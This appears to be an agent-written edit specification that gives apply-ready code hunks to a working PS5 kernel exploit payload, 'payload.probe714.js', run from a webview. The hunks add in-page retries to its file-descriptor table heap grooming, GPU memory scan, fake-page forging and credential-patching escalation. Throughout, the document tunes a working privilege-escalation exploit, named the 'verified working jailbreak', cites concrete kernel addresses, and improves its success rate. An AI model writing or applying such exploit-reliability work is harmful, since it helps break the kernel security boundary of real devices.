# probe714 in-page multishot — apply-ready edit spec (§C of reliability-multishot)

**Author:** MultishotImpl · **Target:** `galberik-userland/document/en/ps5/src/poc/payload.probe714.js` (1622 lines).
**Scope:** static only, operator applies. No `boot.js` changes (confirmed §C1 below). `node --check`-validated new code.

Goal: run groom→dump→scan→hit **N times inside one webview load** (re-roll by progressive fdtable growth), so a miss re-rolls in-page instead of paying ~30 s nav per attempt. On a hit, hand off to the **existing, verified** escalate ladder unchanged.

---

## 0. Design decision — round-rebase, not a literal `switch(q.stage)` (READ FIRST)

§C6.3 asks to "replace the `if (R===k)` ladder with `switch(q.stage)`". I did **not** do a literal switch rewrite, and here is why — this is the one substantive deviation from the doc, flagged for Main:

- The attempt-0 ladder (R0–R16 groom + R17–R19/R20+ escalate) is the **verified working jailbreak** (`rootFinal=1 jitOk=1 pristine=1`). A wholesale `switch` rewrite of a 1622-line file — including the ~160-line R15 scan body and the ~700-line R20+ phase machine — is high regression risk and cannot be expressed as clean anchored hunks.
- `boot.js` drives the payload by a **monotonic `POC_ROUND` counter** and only breaks on `poc_done()===true` (verified §C1). It never branches on the round value. So an *internal round rebase* reproduces a stage machine exactly: define an **effective round** `R = POC_ROUND - q.roundBase`, and move `q.roundBase` to re-enter earlier effective rounds. The existing `if (R===k)` blocks become the stage bodies, **unchanged**.

**Stage ↔ effective-round map (what each stage reuses):**

| stage (§C4) | effective round(s) | existing code reused | repeated? |
|---|---|---|---|
| `init` | R0, R1, R2 | open/mmap/mlock/leak | once (attempt 0 only; never re-mapped) |
| `spray` | **R10** (pinned via `roundBase++`) | R10–R14 `p714DupRaw(680)` branch | per attempt |
| `dump` | R15 (poc_run) | R15 GPU submit of P+P2 | per attempt |
| `scan` | R15 (poc_done) | R15 scan body (`FindTablePage`+fake page) | per attempt |
| `hit` | R16 | R16 candFds `F_GETFL` sweep | per attempt |
| `escalate` | R17–R19, R20+ | cred read/patch + walk/remap/jit phase machine | once (on hit) |
| `cleanup` | R20+ `q.phase==='cleanup'` | batched close loop | once (success) / skipped (failure → fast reload) |

Why effective round **10** for spray: R10–R14 are five identical `p714DupRaw(t,q.zeroFd,680)+errno` blocks with no one-time ops. Pinning the spray at effective **10** and looping via `roundBase++` gives an arbitrarily long, variable-length spray reusing that block verbatim, while R11–R14/R17–R19 are simply never mapped during a re-roll. `trunc0/trunc2`/`mprotect` live only in R9, which is **never re-mapped** (donors are frozen — §C2, correct not to re-trunc).

The `switch(q.stage)` and the round-rebase are **behaviorally identical**; the rebase is strictly fewer, safer edits. Every §C6 item is still delivered (mapping in §9 below).

---

## 1. CRITICAL correctness — close-vs-grow (resolves the assignment's RLIMIT concern)

The assignment says: *"a re-spray without closing prior dups exhausts RLIMIT_NOFILE — spec the exact close-then-respray ordering."* After grounding this in the kernel audit, **the correct mechanism is the opposite of close-then-respray**, and I must flag this contradiction explicitly:

- `fdgrowtable`/`fdalloc` (`0x809392e0`) **only grow**; `kern_close` (`0x80939c70`) zeroes the slot + clears the bitmap bit **but never shrinks `fd_nfiles`** (verified `14.22/fd-audit-core-dupclose.md`). So **close-then-respray re-fills freed low slots in the *same* already-grown `fdescenttbl` allocation → same physical pages → NO re-roll.** Closing between attempts is not just wasteful, it *destroys* the attempts you need to grow past the current ceiling.
- The only in-process re-roll is **progressive growth**: spray *past the next size-class boundary* so `fdgrowtable` frees the current table and allocates a larger one → fresh placement; the freed old table recycles its donor pages automatically (§C2).

**Therefore the spec NEVER closes between attempts.** The ordering is: *grow, never close, until the hit lands or `ENFILE`*. The RLIMIT_NOFILE bound is handled by **detecting `ENFILE` on the live `dup` return** (`q.sprayExhausted`), not by closing. All dups across all attempts are closed exactly once, at the very end, in the `cleanup` stage (success) — or not at all on failure, because the process is reloaded (killed) anyway, so failure returns `true` immediately for the fastest reload.

> If the operator empirically finds the WebProcess `RLIMIT_NOFILE` so small that progressive growth yields only 1 attempt, there is **no** close-based workaround that re-rolls — the next lever is more/bigger donor regions (§B2 of the AGENT doc), not closing.

**Self-terminating bound (§C2):** each attempt must *at least double the fd count* to guarantee crossing the next (doubling) size class. `rollTarget = lastDup + (lastDup - firstDup + 1) + margin`. Deep attempts therefore cost ~2× the rounds of the prior one; combined with `P714_ROUNDS=240` and `ENFILE`, expect ~2–4 real re-rolls, not 8. `maxAttempts` is a ceiling, not a target.

---

## 2. Conflicts with already-applied edits — checked, NONE

- **Band-probe / slot (reliability-alignment, applied):** `p714FindTablePage` strides `q.firstDup..q.lastDup` by `P714_PROBE_PITCH`, and R16 decodes `hitSlot`. These read `q.firstDup`/`q.lastDup` only. Both are honored by multishot: `firstDup` PERSISTS (set once at R1), `lastDup` grows per attempt and is already updated by R15's `rv('dupEnd')` and by the new spray loop. **No conflict** — multishot makes the band-probe span the full grown range, which is exactly what it was built for.
- **B1 trunc2-in-R9 reorder (applied):** `trunc0`+`trunc2`+both `mprotect`s now live in R9; R15's `mpc2/mpg2/tr2=-3` are placeholders. R9 is a one-time effective round, **never re-mapped** during a re-roll (donors frozen). The spec adds nothing to R9 and does not move the truncs. **No conflict.**

No edit in this spec touches the R9 block, the band-probe math, the escalate (R17–R19/R20+) bodies, or the scan body.

---

## 3. New constants (edit A)

**Anchor** (line 15):
```
const P714_ROUNDS = 72;
```
**Replace with:**
```
const P714_ROUNDS = 240;
const P714_MAX_ATTEMPTS = 6;      // ceiling; ENFILE + round budget usually cap earlier (§C2)
const P714_ROLL_CHUNK = 680;      // dups per spray round (== attempt-0 R10-R14 chunk, fits ROP budget)
const P714_ROLL_MARGIN = 256;     // extra dups to be sure we cross the next size class
```

---

## 4. q-state additions (edit B)

**Anchor** (line 327, inside `poc_prepare`):
```
  q.firstDup = -1; q.lastDup = -1; q.preEndFd = -1;
```
**Replace with:**
```
  q.firstDup = -1; q.lastDup = -1; q.preEndFd = -1;
  // --- multishot (in-page re-roll) ---
  q.attempt = 0; q.maxAttempts = P714_MAX_ATTEMPTS;
  q.roundBase = 0;            // effective round R = POC_ROUND - q.roundBase
  q.reroll = false;           // true once we are re-rolling in-page
  q.rollTarget = 0;           // dup-top fd the current spray must reach to cross a boundary
  q.attemptLo = -1;           // first dup of the current attempt's growth increment
  q.sprayExhausted = false;   // set on ENFILE from the live dup return
```
`q.rootOk` is already initialized `false` in the existing mega-init line — no change needed there. `q.firstDup` PERSISTS (the cleanup range start); never reset per §C3.

---

## 5. Helpers: reset + trigger (edit C)

**Anchor** — insert immediately **before** `function poc_run() {` (line 429). (Place these two helpers together above `poc_run`.)

**Insert:**
```
// §C3 RESET: clear per-attempt scan/hit state so a prior attempt's success
// cannot leak into the next scan. PERSISTS (never cleared): slide/slideCount,
// all primitive fds + GPU mappings, q.firstDup, root-once latches.
function p714ResetAttempt(q) {
  q.exploitReady = false; q.p24pg = -1; q.tbBpg = -1; q.tbOff = -1; q.tbFp = '0'; q.tbCount = 0;
  q.candFds = []; q.hitFd = -1; q.hitSlot = -1; q.fakeK = 0n; q.fakeK2 = 0n;
  q.wrTarget = 0n; q.origFp = 0n; q.origFp2 = 0n; q.kBase = 0n; q.expRead = -1;
  q.readSafe = false; q.twentyTwo = false; q.slotOffs = []; q.pageBOrig = null;
  q.cred = 0n; q.credLo = -1; q.credHi = -1; q.credOk = false;
}

// Re-roll decision shared by the scan (ready=0) and hit (hit<0) miss paths.
// Returns 'reroll' | 'exhausted' | 'rooted'. NEVER closes dups (§1): progressive
// growth is the only re-roll; RLIMIT is bounded by ENFILE (q.sprayExhausted).
function p714TriggerReroll(q, Rphys) {
  if (q.rootOk) return 'rooted';                               // already won -> never re-groom (§C7)
  if (q.attempt + 1 >= q.maxAttempts || q.sprayExhausted) return 'exhausted';
  q.attempt++;
  p714ResetAttempt(q);
  q.attemptLo = q.lastDup + 1;
  q.rollTarget = q.lastDup + (q.lastDup - q.firstDup + 1) + P714_ROLL_MARGIN; // >= double -> cross class
  q.reroll = true;
  q.roundBase = Rphys + 1 - 10;   // next physical round -> effective round 10 (spray)
  return 'reroll';
}
```

---

## 6. Effective-round headers (edits D, E)

### D — `poc_run` header

**Anchor** (lines 430–431):
```
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const q = p714;
```
**Replace with:**
```
  const t = native_context.targets;
  const q = p714;
  const Rphys = globalThis.POC_ROUND;
  const R = Rphys - q.roundBase;   // effective (stage) round
```

### E — `poc_done` header

**Anchor** (lines 964–965):
```
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const q = p714;
```
**Replace with:**
```
  const v = globalThis.POC_PREV;
  const q = p714;
  const Rphys = globalThis.POC_ROUND;
  const R = Rphys - q.roundBase;   // effective (stage) round
```

> After D/E, every `R` in both functions is the *effective* round (correct for all branch dispatch). The only two sites that need the **physical** round are the cleanup-final checks — fixed in edit I.

---

## 7. Spray stage (edits F, G)

### F — `poc_run` R10–R14: append the spray top-marker on re-roll

**Anchor** (lines 527–534):
```
  if (R >= 10 && R <= 14) {
    if (q.stop) return [p714E()];
    const calls = [];
    calls.push({ raw: p714DupRaw(t, q.zeroFd, 680), tag: 'd' + R });
    calls.push(p714E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
```
**Replace with:**
```
  if (R >= 10 && R <= 14) {
    if (q.stop) return [p714E()];
    const calls = [];
    calls.push({ raw: p714DupRaw(t, q.zeroFd, P714_ROLL_CHUNK), tag: 'd' + R });
    if (q.reroll) calls.push(p714S(41, [q.zeroFd], 'rollTop')); // capture new top + detect ENFILE
    calls.push(p714E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
```
(`680` → `P714_ROLL_CHUNK` is value-identical; keeps the chunk tunable in one place. Attempt 0 has `q.reroll===false`, so its R10–R14 behavior is byte-identical to today.)

### G — `poc_done` R10–R14: the spray loop

**Anchor** (line 1027):
```
  if (R >= 10 && R <= 14) return false;
```
**Replace with:**
```
  if (R >= 10 && R <= 14) {
    if (q.reroll) {
      const top = rv('rollTop');
      if (top < 0) q.sprayExhausted = true; else q.lastDup = top;   // ENFILE -> stop growing
      if (!q.sprayExhausted && q.lastDup < q.rollTarget) {
        q.roundBase = q.roundBase + 1;        // keep next physical round at effective 10 (spray more)
      } else {
        q.roundBase = Rphys + 1 - 15;         // boundary crossed (or ENFILE) -> effective 15 (dump+scan)
      }
      p714Sync('P714FS', `att=${q.attempt}|stage=spray|top=${q.lastDup}|target=${q.rollTarget}|exh=${q.sprayExhausted ? 1 : 0}`);
    }
    return false;
  }
```
Attempt 0 never enters this with `q.reroll` true (it streams R2–R15 once), so attempt-0 behavior is unchanged.

---

## 8. Scan early-abort, hit transition, cleanup range, beacons (edits H, I)

### H1 — R15 `poc_done`: widen `closeEnabled` to the full multi-attempt range (§C6.7)

**Anchor** (line 1036):
```
    q.closeEnabled = (start > 0 && end >= start && cnt === P714_TOTAL_DUPS);
```
**Replace with:**
```
    q.closeEnabled = (start > 0 && end >= start);   // multishot: range is firstDup..lastDup over ALL attempts, not a fixed count
```
(`cnt` is still computed and beaconed on line 1183 — leave that line alone.) Without this, a successful *re-roll* (cnt ≠ 8220) would leave `closeEnabled=false` → the now-root process would never close its dups. Attempt-0 success still satisfies the widened condition.

### H2 — R15 `poc_done`: re-roll on scan miss (ready=0) instead of idling to R16+ (§C5)

**Anchor** (lines 1181–1183 — the scan-end beacon then `return false`):
```
    p714Sync('P714E', `firstDup=${start}|lastDup=${end}|range=${start}..${end}:${cnt}:${q.closeEnabled ? 1 : 0}|mpc2=${mpc2}|mpg2=${mpg2}|tr2=${tr2}|c1cap8k=${c1.cap8k.join(',')}|c1cap16k=${c1.cap16k.join(',')}|c1tails=${q.leakCand.join(';')}|c1pages=${c1.pages}|c2cap8k=${c2.cap8k.join(',')}|c2cap16k=${c2.cap16k.join(',')}|c2tails=${c2.tails.map(t => `p${t.pg}:0x${t.val}:z${t.zero}`).join(';')}|c2pages=${c2.pages}|c1ptrs=${c1.ptrs.join(',')}|c2ptrs=${c2.ptrs.join(',')}|note=${note}|err=${err}`);
    return false;
  }
```
**Replace with** (same beacon line, plus `att=`/`stage=` and the miss transition before `return false`):
```
    p714Sync('P714E', `att=${q.attempt}|stage=scan|firstDup=${start}|lastDup=${end}|range=${start}..${end}:${cnt}:${q.closeEnabled ? 1 : 0}|mpc2=${mpc2}|mpg2=${mpg2}|tr2=${tr2}|c1cap8k=${c1.cap8k.join(',')}|c1cap16k=${c1.cap16k.join(',')}|c1tails=${q.leakCand.join(';')}|c1pages=${c1.pages}|c2cap8k=${c2.cap8k.join(',')}|c2cap16k=${c2.cap16k.join(',')}|c2tails=${c2.tails.map(t => `p${t.pg}:0x${t.val}:z${t.zero}`).join(';')}|c2pages=${c2.pages}|c1ptrs=${c1.ptrs.join(',')}|c2ptrs=${c2.ptrs.join(',')}|note=${note}|err=${err}`);
    if (!q.exploitReady) {                                    // §C5: scan miss -> re-roll now, skip the hit round
      const act = p714TriggerReroll(q, Rphys);
      if (act !== 'reroll') { p714Sync('P714$', `att=${q.attempt}|stage=exhausted-scan|ready=0`); return true; }
    }
    return false;
  }
```
On miss, `p714TriggerReroll` sets `roundBase` so the next physical round maps to effective 10 (spray) — the R16 hit round is skipped entirely. On success (`exploitReady===true`) nothing changes: effective 16 (R16) runs next. This fires for attempt 0's first miss too (`q.attempt` 0→1), which is the single biggest time saving (ready=0 ≈ 60% of runs).

### H3 — R16 `poc_done`: hit → escalate, miss → re-roll / fast-reload (§C5)

**Anchor** (lines 1197–1202 — the R16 tail):
```
    // Guard: recovered slot-0 fd and the whole run must stay inside the dup range.
    if (hit >= 0 && (hit < q.firstDup || hit + (P714_RUNLEN - 1) > q.lastDup)) { hit = -1; hitSlot = -1; }
    q.hitFd = hit; q.hitSlot = hitSlot;
    p714Sync('P714F', `ready=${q.exploitReady ? 1 : 0}|p24=${q.p24pg}|tbB=${q.tbBpg}|tbOff=0x${q.tbOff.toString(16)}|slot=${hitSlot}|ncand=${q.candFds.length}|kfake=0x${q.fakeK.toString(16)}|want=${q.wantFake}|hit=${hit}|ok=${hit >= 0 ? 1 : 0}|vals=${vals.join(',')}|wc=${wc},${wcb}|rc=${rc},${rcb}|sub=${sa},${sb}|sl=${sla},${slb}|err=${err}`);
    if (q.pageBOrig) write_buffer(q.pat, q.pageBOrig);
    return false;
  }
```
**Replace with** (add `att=` to the beacon, and the transition after restoring pageB):
```
    // Guard: recovered slot-0 fd and the whole run must stay inside the dup range.
    if (hit >= 0 && (hit < q.firstDup || hit + (P714_RUNLEN - 1) > q.lastDup)) { hit = -1; hitSlot = -1; }
    q.hitFd = hit; q.hitSlot = hitSlot;
    p714Sync('P714F', `att=${q.attempt}|stage=hit|ready=${q.exploitReady ? 1 : 0}|p24=${q.p24pg}|tbB=${q.tbBpg}|tbOff=0x${q.tbOff.toString(16)}|slot=${hitSlot}|ncand=${q.candFds.length}|kfake=0x${q.fakeK.toString(16)}|want=${q.wantFake}|hit=${hit}|ok=${hit >= 0 ? 1 : 0}|vals=${vals.join(',')}|wc=${wc},${wcb}|rc=${rc},${rcb}|sub=${sa},${sb}|sl=${sla},${slb}|err=${err}`);
    if (q.pageBOrig) write_buffer(q.pat, q.pageBOrig);
    if (hit >= 0) {
      q.reroll = false;                 // hit: leave roundBase as-is -> next physical round = effective 17 (escalate)
    } else {
      const act = p714TriggerReroll(q, Rphys);
      if (act !== 'reroll') { p714Sync('P714$', `att=${q.attempt}|stage=exhausted-hit|hit=-1`); return true; }
    }
    return false;
  }
```
On a hit, `q.roundBase` is unchanged, so the next physical round advances to effective 17 and the **existing** escalate ladder (R17–R19, R20+) runs verbatim — including the root-once path that already produced `rootFinal=1`.

### I — cleanup-final checks must use the PHYSICAL round (edits I1, I2)

Because R is now the *effective* round, the two "last round" checks must switch to `Rphys`, else a re-rolled run (large `roundBase`) never reaches effective `P714_ROUNDS-1` and never closes the init fds / never emits the final beacon.

**I1 — `poc_run` cleanup block.** Anchor (line 948):
```
      if (R === P714_ROUNDS - 1) {
```
**Replace with:**
```
      if (Rphys === P714_ROUNDS - 1) {
```

**I2 — `poc_done` cleanup block.** Anchor (line 1611):
```
      if (R === P714_ROUNDS - 1) {
```
**Replace with:**
```
      if (Rphys === P714_ROUNDS - 1) {
```
(Optionally also append `|att=${q.attempt}` to the P714$ beacon on line 1612 for attempts-per-load visibility — cosmetic, not required.)

---

## 9. §C6 edit-list coverage map

| §C6 item | delivered by |
|---|---|
| 1. `P714_ROUNDS 72→240` | edit A |
| 2. add `q.stage/attempt/maxAttempts/...` | edit B (encoded as `attempt`/`roundBase`/`reroll`/`rollTarget`/`attemptLo`/`sprayExhausted`; "stage" = effective round + `q.phase`) |
| 3. ladder → stage machine, bodies verbatim | edits D/E (effective round) + the round-rebase in F/G/H — bodies unchanged |
| 4. `p714ResetAttempt(q)` | edit C |
| 5. spray increment sizing + ENFILE | edit C (`rollTarget`) + F/G (`rollTop`/`sprayExhausted`) |
| 6. §B1 trunc reorder | already applied (R9) — **not re-touched**; donors frozen, never re-trunc (§2) |
| 7. cleanup range over all attempts | edit H1 (`closeEnabled`) + I (physical-round final) — `cleanupCur=firstDup`, `cleanupEnd=lastDup` already set at R15 line 1039 |
| 8. beacons `att=`/`stage=` | H2 (`P714E`), H3 (`P714F`), G (`P714FS`), exhaustion `P714$`, optional I2 |

No `boot.js` edit (§C1 verified: loop at boot.js 555, breaks only on `poc_done()===true` at 723–728, never branches on `POC_ROUND`).

---

## 10. End-to-end round trace (sanity)

```
attempt 0 (roundBase=0, reroll=false):
  phys 0..2  -> eff 0,1,2   init (open/mmap/mlock/leak, first dups)
  phys 3..15 -> eff 3..15   groom spray + R9 trunc + R15 dump+scan
  R15 scan:  ready=1 -> eff16 next ;  ready=0 -> TriggerReroll (attempt 1)
  phys 16    -> eff 16      hit sweep
  R16: hit>=0 -> escalate ; hit<0 -> TriggerReroll (attempt 1)

re-roll (TriggerReroll set roundBase=phys+1-10, reroll=true, rollTarget=~2x top):
  spray: eff 10 pinned by roundBase++ each round, 680+rollTop dups/round,
         until lastDup>=rollTarget  (or rollTop<0 -> sprayExhausted)
  then   roundBase=phys+1-15 -> eff 15 dump+scan -> eff 16 hit
  hit>=0 -> reroll=false, roundBase unchanged -> eff 17 escalate (verified path)
  hit<0 and attempts left -> TriggerReroll again (progressive growth, NO close)
  hit<0 and exhausted/ENFILE -> P714$ beacon + return true (fast reload)

escalate (on any hit): eff 17,18,19, then R20+ q.phase machine
  walk->remap_read->(jit_cred/read/write)->remap_write->verify->donor_post->cleanup
  cleanup: closeEnabled (widened) closes [firstDup..lastDup] across ALL attempts,
           690/round; final init-fd close + P714$ at Rphys===P714_ROUNDS-1 -> return true
```

---

## 11. Caveats / open items for the operator

- **Boundary values are assumed-doubling.** `rollTarget = 2×count + margin` guarantees crossing the next class under the (verified) doubling-grow model. If on-console `preEndFd`/`dupEnd`/`P714FS top=` beacons show a non-doubling class ladder, adjust `P714_ROLL_MARGIN` / the `rollTarget` formula; the mechanism is unchanged.
- **Round budget vs deep attempts.** Each attempt costs ~2× the prior one's spray rounds. With `P714_ROUNDS=240`, expect ~2–4 real re-rolls before the budget or `ENFILE` caps it. If `P714FS` shows many spray rounds and escalate/cleanup risk overrunning 240, raise `P714_ROUNDS` (boot caps at 4096) rather than lowering `P714_ROLL_CHUNK`.
- **Donor decay across attempts (§B3).** Freed donor pages can be reclaimed by unrelated allocations between attempts. Re-rolls are back-to-back (no sleeps beyond the GPU `sleep50`), minimizing this; it is a probability, not a correctness, issue.
- **Root-once is enforced** by `p714TriggerReroll`'s `if (q.rootOk) return 'rooted'` plus the fact that re-roll triggers only fire on a *miss* (pre-escalate). A rooted process never re-grooms (§C7).
- **Failure reloads fast** by design: the exhaustion paths `return true` immediately (no cleanup), since the webview process is killed on reload. Only the success path runs the full restore+cleanup.
- `node --check` passed on the new helpers (`p714ResetAttempt`, `p714TriggerReroll`), both header rewrites, the F/G spray branch, and the H3 transition (validated in an isolated harness mirroring these hunks).
